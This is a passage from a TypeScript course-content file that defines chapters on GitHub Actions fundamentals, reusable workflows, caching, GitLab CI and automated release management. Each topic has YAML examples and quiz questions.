import { Chapter, Topic } from '../types';

export const chapters: Chapter[] = [
  {
    id: 'ch-gha-basics',
    number: 1,
    title: 'GitHub Actions Workflow Fundamentals',
    subtitle: 'Events, runners, DAG jobs, matrix builds & PR gates',
    description:
      'Master workflow triggers, path filters, ephemeral runner isolation, job dependencies (needs:), concurrency cancellation, matrix builds, and failure artifact retention.',
    level: 'Beginner',
    iconName: 'Workflow',
    color: '#6366f1',
    gradient: 'from-indigo-500 to-violet-600',
    topics: [
      {
        id: 'events-triggers-paths',
        title: 'CI/CD Anatomy, First YAML Pipeline, Triggers & Path Filters',
        subtitle: 'CI vs CD, .github/workflows/*.yml anatomy, uses vs run, and smart path filters',
        chapterId: 'ch-gha-basics',
        level: 'Beginner',
        estimatedMinutes: 14,
        summary:
          'Continuous Integration (CI) validates every commit automatically; Continuous Delivery (CD) ships verified artifacts safely. Every `.github/workflows/*.yml` file declares `on:` (triggers), `jobs:` (isolated VMs), `steps:` (`uses:` prebuilt actions vs `run:` shell commands), `$GITHUB_ENV`/`$GITHUB_OUTPUT`, and scoped `GITHUB_TOKEN`.',
        realWorldScenarioTitle: 'The 40-Minute README Comma Build',
        realWorldScenarioDescription:
          'A developer fixes a typo in `README.md`. Because the workflow used `on: [push]` with no `paths-ignore`, CI spins up 12 runners, builds Docker images, and runs 900 E2E tests.',
        mentalModelAnalogy:
          'A `.github/workflows/ci.yml` file is a factory blueprint: `on:` is the doorbell/motion sensor (`paths-ignore: ["**.md"]` ignores pigeons!), `jobs:` are workbenches, `uses:` plugs in pre-built power tools, and `run:` executes your custom shell scripts.',
        underTheHoodNotes: [
          'Workflow anatomy: `on:` triggers the run -> `jobs:` provisions a fresh VM (`runs-on: ubuntu-latest`) -> `steps:` executes `uses:` (reusable actions) or `run:` (bash commands) sequentially.',
          'Pass variables across steps on the same VM via `$GITHUB_ENV` (env vars) or `$GITHUB_OUTPUT` (step outputs), and use the built-in `GITHUB_TOKEN` (never hardcode PATs for repo API calls).',
          '`pull_request` runs against a temporary merge commit (`refs/pull/<n>/merge`) so you test what the code looks like *after* merging into `main`.',
          'Always define `workflow_dispatch` with typed `inputs:` (`choice`, `boolean`, `string`) on deploy/ops workflows, and note that workflows skipped by `paths-ignore` cannot be Required Status Checks unless fronted by a path-filter job.'
        ],
        keyTakeaways: [
          'CI = build/lint/test on every PR; CD = release/deploy verified artifacts cleanly.',
          'Know the core YAML blocks: `on:`, `jobs:`, `runs-on:`, `steps:`, `uses:`, `run:`, `$GITHUB_OUTPUT`.',
          'Use `paths-ignore: ["**.md", "docs/**"]` to skip pure doc edits and `workflow_dispatch` for manual runs.'
        ],
        codeSample: {
          title: '.github/workflows/ci.yml — First Complete Pipeline',
          description: 'Clean workflow anatomy with smart triggers, uses vs run, and $GITHUB_OUTPUT.',
          language: 'yaml',
          code: `name: CI
on:
  pull_request:
    branches: [main]
    paths-ignore: ['**.md', 'docs/**']
  push:
    branches: [main]
    paths-ignore: ['**.md', 'docs/**']
  workflow_dispatch:

jobs:
  verify:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with: { node-version: 22 }
      - run: npm ci && npm test`
        },
        quiz: [
          {
            id: 'q-trig-1',
            question: 'What is the danger of adding `paths-ignore: ["docs/**"]` to a workflow that is marked as a Required Status Check on `main`?',
            options: [
              'GitHub deletes the docs folder',
              'Docs-only PRs skip the workflow, so the Required Check stays "Expected" forever and blocks merging',
              'It runs the workflow twice',
              'It exposes repository secrets'
            ],
            correctIndex: 1,
            explanation: 'When a workflow is skipped at the trigger level, no check run is reported, leaving required branch protection waiting indefinitely.'
          },
          {
            id: 'q-trig-2',
            question: 'Which trigger allows engineers to manually click "Run workflow" in the GitHub UI with custom input fields?',
            options: ['workflow_call', 'repository_dispatch', 'workflow_dispatch', 'schedule'],
            correctIndex: 2,
            explanation: 'workflow_dispatch enables manual UI/API triggers with typed inputs.'
          }
        ],
        badgeReward: 'Trigger Tactician',
        playgroundType: 'triggers'
      },
      {
        id: 'runners-jobs-needs-steps',
        title: 'Runners, Ephemeral VMs, Jobs DAG (needs:) & Artifacts',
        subtitle: 'Why Job 2 has total amnesia about files built in Job 1',
        chapterId: 'ch-gha-basics',
        level: 'Beginner',
        estimatedMinutes: 13,
        summary:
          'Steps inside one job share the same VM filesystem and environment. Different `jobs:` run in parallel on separate, freshly wiped VMs unless ordered with `needs:` and bridged with `outputs` or `upload-artifact`.',
        realWorldScenarioTitle: 'The Missing dist/ Folder in Deploy',
        realWorldScenarioDescription:
          'A workflow defines `build` and `deploy` jobs. `deploy` runs simultaneously with `build` on a clean VM and crashes immediately because `dist/` does not exist there.',
        mentalModelAnalogy:
          'Steps in a job are cooks sharing one kitchen counter. Jobs are separate kitchens in different buildings: you must explicitly box up food (`upload-artifact`) and wait for delivery (`needs: build`).',
        underTheHoodNotes: [
          'Jobs run concurrently by default; `needs: [lint, test]` turns them into a Directed Acyclic Graph (DAG).',
          'Pass small strings (e.g. image tags, SHAs) between jobs using `jobs.<id>.outputs` instead of uploading files.',
          'Use `actions/upload-artifact@v4` + `download-artifact@v4` for binaries, test reports, and `dist/` bundles.',
          'Set `retention-days: 7` on artifacts so you do not burn storage quota keeping old PR zips for 90 days.'
        ],
        keyTakeaways: [
          'Every `job:` starts on a brand-new ephemeral VM.',
          'Use `needs:` to declare DAG dependencies; use `outputs` for metadata and `upload-artifact` for files.',
          'Keep `retention-days` short (3–14 days) on PR artifacts.'
        ],
        codeSample: {
          title: 'Multi-Job DAG with outputs & Artifacts',
          description: 'Order deploy after build+test and pass build outputs cleanly.',
          language: 'yaml',
          code: `jobs:
  build:
    runs-on: ubuntu-latest
    outputs:
      sha_short: \${{ steps.meta.outputs.sha }}
    steps:
      - uses: actions/checkout@v4
      - id: meta
        run: echo "sha=\${GITHUB_SHA::7}" >> "$GITHUB_OUTPUT"
      - run: npm ci && npm run build
      - uses: actions/upload-artifact@v4
        with: { name: dist, path: dist/, retention-days: 5 }

  deploy:
    needs: [build]
    runs-on: ubuntu-latest
    steps:
      - uses: actions/download-artifact@v4
        with: { name: dist, path: dist/ }
      - run: echo "Deploying \${{ needs.build.outputs.sha_short }}"`
        },
        quiz: [
          {
            id: 'q-dag-1',
            question: 'How do two jobs in the same workflow run by default if neither specifies `needs:`?',
            options: [
              'Top-to-bottom sequentially on the same VM',
              'In parallel on separate, freshly provisioned VMs',
              'Only the first job runs',
              'They share /tmp automatically'
            ],
            correctIndex: 1,
            explanation: 'Jobs without `needs:` execute concurrently on isolated ephemeral runners.'
          },
          {
            id: 'q-dag-2',
            question: 'What is the modern way to pass a short string output (like a version tag) from one step to another or to downstream jobs?',
            options: [
              'echo "::set-output name=..."',
              'Append `key=value` to `$GITHUB_OUTPUT`',
              'Write to /etc/hosts',
              'Use `export` in bash'
            ],
            correctIndex: 1,
            explanation: 'Writing `key=value` to `$GITHUB_OUTPUT` replaced the deprecated `::set-output` workflow command.'
          }
        ],
        badgeReward: 'DAG Architect',
        playgroundType: 'triggers'
      },
      {
        id: 'matrix-builds-concurrency',
        title: 'Matrix Strategies, fail-fast & Concurrency Locks',
        subtitle: 'Testing 6 OS/runtime combos while cancelling zombie PR runs',
        chapterId: 'ch-gha-basics',
        level: 'Intermediate',
        estimatedMinutes: 14,
        summary:
          '`strategy.matrix` fans one job out across multiple Node/Python/OS versions automatically. Meanwhile, `concurrency:` cancels stale in-progress PR runs when new commits arrive — and serializes production deploys.',
        realWorldScenarioTitle: 'The Out-of-Order Staging Race',
        realWorldScenarioDescription:
          'Commit A (slow) and Commit B (fast) both deploy to staging in parallel. Commit B finishes first, then Commit A finishes 2 minutes later and overwrites staging with older code!',
        mentalModelAnalogy:
          '`concurrency` with `cancel-in-progress: true` on PRs is an elevator that stops going to floor 3 the moment you press floor 5. On `main` deploys, `cancel-in-progress: false` is a single-lane bridge.',
        underTheHoodNotes: [
          'Always set `fail-fast: false` on test matrices so one failing Node 20 test does not cancel Node 22 and hide whether the bug is version-specific.',
          'Use `exclude:` and `include:` inside `matrix` to prune pointless OS/version pairs or add extra env vars to one slice.',
          'For PRs: `group: ${{ github.workflow }}-${{ github.ref }}` with `cancel-in-progress: true`.',
          'For Production Deploys: `group: deploy-production` with `cancel-in-progress: false` so deploys queue cleanly and never abort mid-migration!'
        ],
        keyTakeaways: [
          'Set `fail-fast: false` on test matrices for full diagnostic visibility.',
          'Cancel stale PR runs (`cancel-in-progress: true`), NEVER cancel in-flight prod deploys (`false`).',
          'Use `max-parallel` if testing against a shared rate-limited external sandbox.'
        ],
        codeSample: {
          title: 'Concurrency & Test Matrix Pattern',
          description: 'Cancel outdated PR runs and test across Node 20 & 22 without fail-fast.',
          language: 'yaml',
          code: `concurrency:
  group: \${{ github.workflow }}-\${{ github.event.pull_request.number || github.ref }}
  cancel-in-progress: \${{ github.ref != 'refs/heads/main' }}

jobs:
  test:
    runs-on: ubuntu-latest
    strategy:
      fail-fast: false
      matrix:
        node: [20, 22]
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with: { node-version: \${{ matrix.node }} }
      - run: npm test`
        },
        quiz: [
          {
            id: 'q-mat-1',
            question: 'Why should `cancel-in-progress` be `false` on a production deployment concurrency group?',
            options: [
              'GitHub charges extra for `true`',
              'Cancelling a deploy mid-flight can leave database migrations or Terraform state half-applied and locked',
              'It makes builds slower',
              'It disables artifacts'
            ],
            correctIndex: 1,
            explanation: 'Interrupting an active deployment or Terraform apply mid-execution can corrupt state or leave locks orphaned.'
          },
          {
            id: 'q-mat-2',
            question: 'What does `fail-fast: false` do in a `strategy.matrix`?',
            options: [
              'Ignores all test failures',
              'Lets remaining matrix jobs finish even if one combo fails, so you see all broken versions',
              'Skips linting',
              'Retries failed jobs 3 times'
            ],
            correctIndex: 1,
            explanation: 'By default fail-fast is true, cancelling sibling matrix jobs immediately on the first failure.'
          }
        ],
        badgeReward: 'Matrix Coordinator',
        playgroundType: 'triggers'
      },
      {
        id: 'artifacts-logs-pr-gates',
        title: 'Failure Forensics, Step Summaries & Required PR Gates',
        subtitle: 'Saving Playwright traces when tests crash and blocking bad merges',
        chapterId: 'ch-gha-basics',
        level: 'Beginner',
        estimatedMinutes: 12,
        summary:
          'When a job fails, subsequent steps are skipped unless guarded with `if: failure()` or `if: always()`. Combine failure artifact uploads, `$GITHUB_STEP_SUMMARY` Markdown reports, and Branch Protection Rulesets to keep `main` green.',
        realWorldScenarioTitle: 'The Flaky E2E Test With Zero Evidence',
        realWorldScenarioDescription:
          'Playwright fails in CI once every 10 runs, but the upload-report step didn’t have `if: failure()`, so the trace zip was never uploaded.',
        mentalModelAnalogy:
          '`if: failure()` is the airplane black-box ejector: it specifically activates *when* the plane crashes so investigators have the flight data.',
        underTheHoodNotes: [
          '`if: always()` runs even if a prior step failed OR the job was cancelled; `if: failure()` runs only on prior failure.',
          'Write rich Markdown tables or test diffs directly to `$GITHUB_STEP_SUMMARY` so reviewers don’t dig through 5,000 log lines.',
          'Use GitHub **Repository Rulesets** (modern replacement for classic branch protection) to require status checks, linear history, and 1+ code owner reviews.',
          'Never skip `if: !cancelled()` check if you don’t want cleanup steps running on manual cancels.'
        ],
        keyTakeaways: [
          'Always pair test-report/screenshot uploads with `if: failure()` or `if: always()`.',
          'Emit human-friendly summaries to `$GITHUB_STEP_SUMMARY`.',
          'Enforce required checks via Repository Rulesets on `main`.'
        ],
        codeSample: {
          title: 'Diagnostic Uploads & Step Summary',
          description: 'Preserve Playwright traces on failure and render a Markdown summary.',
          language: 'yaml',
          code: `steps:
  - run: npx playwright test
  - uses: actions/upload-artifact@v4
    if: failure()
    with:
      name: playwright-trace
      path: playwright-report/
      retention-days: 7
  - if: always()
    run: |
      echo "### E2E Run Summary" >> "$GITHUB_STEP_SUMMARY"
      echo "- Commit: \`\${{ github.sha }}\`" >> "$GITHUB_STEP_SUMMARY"`
        },
        quiz: [
          {
            id: 'q-art-1',
            question: 'Why did `actions/upload-artifact` not upload your test report after `npm test` exited with code 1?',
            options: [
              'upload-artifact only works on macOS runners',
              'Subsequent steps are skipped after a failure unless `if: failure()` or `if: always()` is set',
              'Artifacts cannot be uploaded from PRs',
              'Exit code 1 deletes the workspace'
            ],
            correctIndex: 1,
            explanation: 'GitHub Actions defaults to `if: success()` for every step, skipping steps once any prior step fails.'
          },
          {
            id: 'q-art-2',
            question: 'Which environment file renders Markdown tables directly on the GitHub Actions run summary page?',
            options: ['$GITHUB_ENV', '$GITHUB_PATH', '$GITHUB_STEP_SUMMARY', '$GITHUB_OUTPUT'],
            correctIndex: 2,
            explanation: 'Appending Markdown to `$GITHUB_STEP_SUMMARY` displays rich formatted output on the workflow summary UI.'
          }
        ],
        badgeReward: 'Gatekeeper',
        playgroundType: 'triggers'
      }
    ]
  },
  {
    id: 'ch-reusable',
    number: 2,
    title: 'Composite Actions & Reusable Workflow Pipelines',
    subtitle: 'DRYing up YAML across 50 repos and slashing build times',
    description:
      'Build typed Composite Actions, share entire multi-job pipelines via workflow_call, turbo-charge builds with lockfile + BuildKit caching, and translate seamlessly to GitLab CI.',
    level: 'Intermediate',
    iconName: 'Layers',
    color: '#8b5cf6',
    gradient: 'from-violet-500 to-purple-600',
    topics: [
      {
        id: 'composite-actions-inputs',
        title: 'Composite Actions (action.yml): Inputs, Outputs & Gotchas',
        subtitle: 'Turning 40 copy-pasted setup lines into a single `uses:` call',
        chapterId: 'ch-reusable',
        level: 'Intermediate',
        estimatedMinutes: 14,
        summary:
          'A Composite Action (`using: "composite"`) packages multiple `run:` and `uses:` steps into a reusable local or versioned module with typed `inputs:` and `outputs:`.',
        realWorldScenarioTitle: 'The 18-Repo Node Upgrade Nightmare',
        realWorldScenarioDescription:
          'Every microservice duplicated 35 lines of Node + pnpm + auth setup. Moving it to `.github/actions/setup-node-app/action.yml` (or a central repo) turns future upgrades into a single PR.',
        mentalModelAnalogy:
          'A Composite Action is a macro/function for steps inside a single job: it runs on the exact same VM as the caller job.',
        underTheHoodNotes: [
          'Every `run:` step inside a composite `action.yml` MUST explicitly specify `shell: bash` (or `pwsh`), unlike normal workflows.',
          'Composite actions CANNOT access `${{ secrets.* }}` directly unless passed explicitly via `inputs:`!',
          'Composite actions run *within* the caller’s step list — they cannot define separate `jobs:` or `environment:` gates.',
          'Local composite actions in the same repo must run AFTER `actions/checkout@v4` so the runner can read `./.github/actions/...`.'
        ],
        keyTakeaways: [
          'Always declare `shell: bash` on every `run:` step in `action.yml`.',
          'Checkout the repo first when calling local `./.github/actions/*` paths.',
          'Pass secrets explicitly as inputs if a composite action needs them.'
        ],
        codeSample: {
          title: '.github/actions/setup-pnpm/action.yml',
          description: 'Clean composite action with typed input and required shell declaration.',
          language: 'yaml',
          code: `name: Setup Node + pnpm
inputs:
  node-version:
    required: false
    default: '22'
runs:
  using: 'composite'
  steps:
    - uses: pnpm/action-setup@v4
      with: { version: 9 }
    - uses: actions/setup-node@v4
      with:
        node-version: \${{ inputs.node-version }}
        cache: 'pnpm'
    - shell: bash
      run: pnpm install --frozen-lockfile`
        },
        quiz: [
          {
            id: 'q-comp-1',
            question: 'Which field is mandatory on every `run:` step inside a Composite Action (`using: composite`)?',
            options: ['timeout-minutes', 'shell (e.g. shell: bash)', 'runs-on', 'needs'],
            correctIndex: 1,
            explanation: 'Composite actions do not assume a default shell, so every `run:` step must specify `shell:`.'
          },
          {
            id: 'q-comp-2',
            question: 'Why does `uses: ./.github/actions/setup` fail if placed as the very first step of a job?',
            options: [
              'Local actions are not supported in GitHub',
              'The runner has not run `actions/checkout` yet, so `.github/actions/setup` is not on disk',
              'Composite actions require Docker',
              'It needs `workflow_call`'
            ],
            correctIndex: 1,
            explanation: 'The runner must check out the repository first before referencing local `./` action paths.'
          }
        ],
        badgeReward: 'Action Composer',
        playgroundType: 'reusable'
      },
      {
        id: 'reusable-workflows-call',
        title: 'Reusable Workflows (workflow_call) & Golden Paths',
        subtitle: 'Standardizing multi-job CI/CD compliance across an entire org',
        chapterId: 'ch-reusable',
        level: 'Intermediate',
        estimatedMinutes: 15,
        summary:
          'While Composite Actions share steps inside one job, `on: workflow_call` shares entire multi-job pipelines (build, Trivy scan, SBOM, staging, prod approval) across repositories with `secrets: inherit`.',
        realWorldScenarioTitle: 'Fifty Microservices, Fifty Broken Pipelines',
        realWorldScenarioDescription:
          'Security mandates Trivy container scanning and SLSA provenance on every service. Instead of editing 50 repos, Platform Engineering adds it once to `org/ci-templates/.github/workflows/service-cd.yml@v2`.',
        mentalModelAnalogy:
          'Composite Action = shared kitchen gadget. `workflow_call` = franchised restaurant blueprint with standardized health inspections.',
        underTheHoodNotes: [
          'Callers reference reusable workflows at the *job* level (`jobs.deploy.uses: org/repo/.github/workflows/x.yml@v2`), NOT inside `steps:`.',
          'Use `secrets: inherit` for trusted internal org workflows, or pass explicit `secrets:` for least privilege.',
          'Reusable workflows can be nested up to 4 levels deep.',
          'Pin reusable workflow versions to major tags (`@v2`) or commit SHAs, never `@main`, so platform changes do not break 50 teams unannounced.'
        ],
        keyTakeaways: [
          'Use `workflow_call` for multi-job pipelines, environments, and security gates.',
          'Use `secrets: inherit` carefully within the same trusted organization.',
          'Version your platform workflows with SemVer tags (`@v1`, `@v2`).'
        ],
        codeSample: {
          title: 'Caller & Callee Reusable Workflow',
          description: 'Define a platform workflow_call template and invoke it from a service repo.',
          language: 'yaml',
          code: `# In org/platform-ci/.github/workflows/node-cd.yml
on:
  workflow_call:
    inputs:
      service: { required: true, type: string }
    secrets:
      DEPLOY_ROLE: { required: true }
jobs:
  build-and-scan:
    runs-on: ubuntu-latest
    steps:
      - run: echo "Building \${{ inputs.service }}"

# In service-repo/.github/workflows/cd.yml
jobs:
  pipeline:
    uses: org/platform-ci/.github/workflows/node-cd.yml@v2
    with: { service: billing-api }
    secrets: inherit`
        },
        quiz: [
          {
            id: 'q-call-1',
            question: 'When should you choose a Reusable Workflow (`workflow_call`) over a Composite Action?',
            options: [
              'When you only need 2 bash commands',
              'When you want to share multiple jobs, `needs:` graphs, `environments`, and secrets across repos',
              'When you need `shell: bash`',
              'When running locally without GitHub'
            ],
            correctIndex: 1,
            explanation: 'Composite actions only encapsulate steps in a single job; `workflow_call` encapsulates whole multi-job pipelines.'
          },
          {
            id: 'q-call-2',
            question: 'Where is a `workflow_call` referenced in a caller YAML?',
            options: ['Under `steps:`', 'At the job level (`jobs.<id>.uses:`)', 'Under `on:`', 'Inside `env:`'],
            correctIndex: 1,
            explanation: 'Reusable workflows are called as a job (`jobs.my_job.uses: ...`), not as a step.'
          }
        ],
        badgeReward: 'Platform Enabler',
        playgroundType: 'reusable'
      },
      {
        id: 'dependency-caching-turbo',
        title: 'Dependency Caching, Lockfile Keys & Docker BuildKit Cache',
        subtitle: 'Cutting 10-minute builds down to 35 seconds',
        chapterId: 'ch-reusable',
        level: 'Intermediate',
        estimatedMinutes: 14,
        summary:
          'Ephemeral runners start cold. Smart caching hashes lockfiles (`hashFiles("**/pnpm-lock.yaml")`), uses `restore-keys` prefixes for partial hits, and wires Docker BuildKit `type=gha` so unchanged layers never rebuild.',
        realWorldScenarioTitle: 'The 1.4GB Daily Redownload Tax',
        realWorldScenarioDescription:
          'A monorepo runs `npm ci` + `docker build` 200 times/day with zero caching, burning 2,000+ runner minutes daily. Enabling `setup-node` `cache` + BuildKit `type=gha` drops average CI from 9m to 1m 20s.',
        mentalModelAnalogy:
          'Caching is keeping pre-chopped mirepoix in the walk-in fridge keyed by the menu hash (`hashFiles`). If the menu changes slightly, `restore-keys` grabs yesterday’s closest prep.',
        underTheHoodNotes: [
          'Built-in caching in `actions/setup-node`, `setup-python`, `setup-go`, and `Swatinem/rust-cache` handles store paths automatically.',
          'GitHub Actions scopes caches by branch: feature PRs can *read* caches from their base branch/`main`, but cannot overwrite `main` caches (cache poisoning protection).',
          'Each repo gets a 10GB total cache quota (LRU eviction); avoid caching huge `node_modules` if caching the pnpm/npm store directory is smaller and cleaner.',
          'For Docker, `cache-from: type=gha` + `cache-to: type=gha,mode=max` caches *all* multi-stage intermediate layers.'
        ],
        keyTakeaways: [
          'Key caches on `runner.os` + `hashFiles("**/lockfile")`.',
          'Use `cache-to: type=gha,mode=max` for multi-stage Docker builds.',
          'Understand branch cache isolation so PR misses don’t surprise you.'
        ],
        codeSample: {
          title: 'Lockfile Hash & BuildKit GHA Cache',
          description: 'Cache dependencies and multi-stage Docker layers cleanly.',
          language: 'yaml',
          code: `steps:
  - uses: actions/checkout@v4
  - uses: actions/setup-node@v4
    with:
      node-version: 22
      cache: 'npm'
  - uses: docker/setup-buildx-action@v3
  - uses: docker/build-push-action@v6
    with:
      push: false
      cache-from: type=gha
      cache-to: type=gha,mode=max`
        },
        quiz: [
          {
            id: 'q-cache-1',
            question: 'Why does `mode=max` matter in `cache-to: type=gha,mode=max` for multi-stage Dockerfiles?',
            options: [
              'It uses maximum CPU cores',
              'It caches intermediate builder stage layers (not just the final runtime stage)',
              'It disables layer compression',
              'It bypasses 10GB limits'
            ],
            correctIndex: 1,
            explanation: 'Default `mode=min` only exports layers in the final image; `mode=max` caches intermediate build stages too.'
          },
          {
            id: 'q-cache-2',
            question: 'Can an untrusted feature-branch PR overwrite the `main` branch’s Actions cache?',
            options: [
              'Yes, caches are global',
              'No — GitHub isolates caches by branch so PRs can read `main` caches but write only to their own branch scope',
              'Only if `restore-keys` is set',
              'Only for public repos'
            ],
            correctIndex: 1,
            explanation: 'Branch-level cache scoping prevents PRs from poisoning caches used by protected `main` builds.'
          }
        ],
        badgeReward: 'Cache Turbocharger',
        playgroundType: 'reusable'
      },
      {
        id: 'gitlab-ci-dags-comparison',
        title: 'GitLab CI vs GitHub Actions: Stages, Rules & DAGs',
        subtitle: 'Being bilingual across the two biggest CI engines',
        chapterId: 'ch-reusable',
        level: 'Intermediate',
        estimatedMinutes: 13,
        summary:
          'GitHub Actions runs jobs in parallel unless `needs:` links them; GitLab CI runs `stages:` sequentially unless `needs:` breaks stage barriers into a fast DAG. Keeping core logic in scripts makes both effortless.',
        realWorldScenarioTitle: 'Migrating Between GitHub and GitLab',
        realWorldScenarioDescription:
          'A team acquires a company on GitLab. Their `.gitlab-ci.yml` takes 25 minutes because `deploy_docs` waits for slow `integration_tests` in an earlier stage. Adding `needs: [build_docs]` cuts docs deploys to 45 seconds.',
        mentalModelAnalogy:
          'GitHub Actions is parallel-first (add `needs:` to wait). GitLab CI is stage-first (add `needs:` to skip waiting).',
        underTheHoodNotes: [
          'In `.gitlab-ci.yml`, `rules:` replaced legacy `only:`/`except:` for clean Merge Request vs main branch conditions.',
          'GitLab `artifacts: paths:` automatically passes files to subsequent stages unless limited by `dependencies: []`.',
          'Both platforms support OIDC (`id_tokens:` in GitLab, `id-token: write` in GitHub), matrix parallelization, and protected environments.',
          'When teams move off hosted runners (to reach private VPC databases, use custom GPUs, or cut cost at scale), deploy **Actions Runner Controller (ARC)** on Kubernetes so self-hosted runners stay **ephemeral** per job — preventing cross-job state leaks and secret contamination!',
          'Put complex test/build commands in `Makefile` or `scripts/ci.sh` so YAML stays a thin orchestrator.'
        ],
        keyTakeaways: [
          'Use `needs:` in GitLab CI to turn sequential stages into a fast DAG, and `rules:` over `only:/except:`.',
          'Prefer ephemeral Kubernetes ARC runners over long-lived static self-hosted VMs.',
          'Keep build logic in repo scripts so CI platforms stay interchangeable.'
        ],
        codeSample: {
          title: '.gitlab-ci.yml DAG & Rules Example',
          description: 'Break stage barriers with needs: and filter MR vs main with rules:.',
          language: 'yaml',
          code: `stages: [build, test, deploy]

build_app:
  stage: build
  script: npm ci && npm run build
  artifacts: { paths: [dist/], expire_in: 1 day }

deploy_prod:
  stage: deploy
  needs: [build_app]
  rules:
    - if: '$CI_COMMIT_BRANCH == "main"'
      when: manual
  script: ./scripts/deploy.sh`
        },
        quiz: [
          {
            id: 'q-gl-1',
            question: 'How do you make a GitLab CI job start as soon as its upstream dependency finishes without waiting for the entire previous stage?',
            options: ['Add `fast: true`', 'Use `needs: [job_name]`', 'Remove `stages:` completely', 'Use `parallel:`'],
            correctIndex: 1,
            explanation: '`needs:` creates a Directed Acyclic Graph (DAG) relationship so jobs start as soon as their specific dependencies complete.'
          },
          {
            id: 'q-gl-2',
            question: 'Which GitLab CI keyword is the modern replacement for `only:` and `except:`?',
            options: ['if_branch:', 'rules:', 'triggers:', 'conditions:'],
            correctIndex: 1,
            explanation: '`rules:` provides cleaner, composable `if:` and `changes:` expressions.'
          }
        ],
        badgeReward: 'CI Polyglot',
        playgroundType: 'reusable'
      }
    ]
  },
  {
    id: 'ch-release',
    number: 3,
    title: 'Release Management, Semantic Versioning & Changelogs',
    subtitle: 'Deterministic SemVer, Release PRs, Trusted Publishing & SLSA',
    description:
      'Automate Semantic Versioning from Conventional Commits, generate changelogs with release-please & changesets, publish npm/PyPI via OIDC Trusted Publishing, and sign SLSA build provenance.',
    level: 'Intermediate',
    iconName: 'Tag',
    color: '#f59e0b',
    gradient: 'from-amber-500 to-orange-600',
    topics: [
      {
        id: 'conventional-commits-semver',
        title: 'Conventional Commits & Deterministic Semantic Versioning',
        subtitle: 'Turning `feat:`, `fix:`, and `!:` into exact `MAJOR.MINOR.PATCH` bumps',
        chapterId: 'ch-release',
        level: 'Beginner',
        estimatedMinutes: 12,
        summary:
          'Semantic Versioning (`MAJOR.MINOR.PATCH`) communicates risk to consumers. Conventional Commits (`fix:`, `feat:`, `feat!:`) let CI validate PR titles and compute the next version deterministically without human guesswork.',
        realWorldScenarioTitle: 'The Surprise Breaking Change in v1.4.2',
        realWorldScenarioDescription:
          'A team manually tags a breaking API change as a patch release (`1.4.2`). Every downstream service using `^1.4.0` auto-installs it and crashes in production.',
        mentalModelAnalogy:
          'SemVer is a nutrition label for upgrades: `PATCH` = typo/bug fix, `MINOR` = new backwards-compatible dish, `MAJOR` (`!:` / `BREAKING CHANGE`) = changed the recipe, check before eating!',
        underTheHoodNotes: [
          '`fix:` -> PATCH (`1.0.0` -> `1.0.1`); `feat:` -> MINOR (`1.0.1` -> `1.1.0`); `feat!:` or `BREAKING CHANGE:` footer -> MAJOR (`1.1.0` -> `2.0.0`).',
          'Enforce Conventional Commits on PR titles (e.g., `amannn/action-semantic-pull-request`) + Squash & Merge so developers don’t have to rebase messy WIP commits.',
          'Pre-1.0 (`0.x.y`) allows breaking changes in minor bumps, though locking a stable `1.0.0` contract early helps consumers.'
        ],
        keyTakeaways: [
          'Lint PR titles with `action-semantic-pull-request` + Squash & Merge.',
          '`fix:` = PATCH, `feat:` = MINOR, `!:` / `BREAKING CHANGE:` = MAJOR.',
          'Never push breaking changes in a MINOR or PATCH release.'
        ],
        codeSample: {
          title: 'PR Title Conventional Commit Lint',
          description: 'Enforce SemVer-ready PR titles before merge.',
          language: 'yaml',
          code: `on:
  pull_request_target:
    types: [opened, edited, synchronize]
permissions:
  pull-requests: read
jobs:
  lint-title:
    runs-on: ubuntu-latest
    steps:
      - uses: amannn/action-semantic-pull-request@v5
        env:
          GITHUB_TOKEN: \${{ secrets.GITHUB_TOKEN }}`
        },
        quiz: [
          {
            id: 'q-sem-1',
            question: 'Given current version `2.3.4`, what version does `feat(payments): add Apple Pay` produce?',
            options: ['2.3.5', '2.4.0', '3.0.0', '2.3.4-beta'],
            correctIndex: 1,
            explanation: '`feat:` introduces a backwards-compatible feature, bumping MINOR and resetting PATCH to 0 (`2.4.0`).'
          },
          {
            id: 'q-sem-2',
            question: 'What triggers a MAJOR version bump (`2.4.0` -> `3.0.0`) in Conventional Commits?',
            options: ['chore:', 'docs:', 'A `!` after the type (`feat!:`) or `BREAKING CHANGE:` in the commit footer', 'perf:'],
            correctIndex: 2,
            explanation: 'Breaking changes signaled via `!` or `BREAKING CHANGE:` increment the MAJOR version.'
          }
        ],
        badgeReward: 'SemVer Purist',
        playgroundType: 'release'
      },
      {
        id: 'automated-changelogs-changesets',
        title: 'Automated Release PRs: release-please & Changesets',
        subtitle: 'Bots write CHANGELOG.md and cut GitHub Releases when you merge',
        chapterId: 'ch-release',
        level: 'Intermediate',
        estimatedMinutes: 13,
        summary:
          'Instead of pushing raw version-bump commits straight to `main` (which breaks branch protection), tools like `release-please` and `changesets` maintain an always-ready **Release PR**. Merging that PR cuts the Git tag and GitHub Release.',
        realWorldScenarioTitle: 'Protected `main` Blocks `semantic-release` Push',
        realWorldScenarioDescription:
          'A team turns on strict branch protection ("no direct pushes to `main`"). Their old release script fails because it tries to `git push` `package.json` directly to `main`. `release-please` solves this cleanly via a PR!',
        mentalModelAnalogy:
          '`release-please` is an assistant who quietly drafts the release notes and version bump in a PR folder all week. When you’re ready to ship, you just review and click Merge.',
        underTheHoodNotes: [
          '`release-please` works great for single apps/repos driven by Conventional Commits.',
          '`changesets` shines in JS/TS monorepos (`pnpm` / `turborepo`) where multiple packages bump independently with human-written summaries.',
          'Note: commits pushed using default `GITHUB_TOKEN` do NOT trigger follow-up workflows (`on: push: tags`) — use a GitHub App token if downstream workflows must chain!'
        ],
        keyTakeaways: [
          'Use Release PRs (`release-please` / `changesets`) so releases respect branch protection on `main`.',
          'Know the `GITHUB_TOKEN` recursion rule: tag pushes from `GITHUB_TOKEN` won’t trigger other workflows unless using a GitHub App token.',
          'Keep `CHANGELOG.md` machine-generated and human-reviewed.'
        ],
        codeSample: {
          title: 'Automated Release PR with release-please',
          description: 'Maintain a Release PR on main and tag GitHub Releases on merge.',
          language: 'yaml',
          code: `on:
  push:
    branches: [main]
permissions:
  contents: write
  pull-requests: write
jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - uses: googleapis/release-please-action@v4
        id: rp
        with: { release-type: node }
      - if: \${{ steps.rp.outputs.release_created }}
        run: echo "Released \${{ steps.rp.outputs.tag_name }}!"`
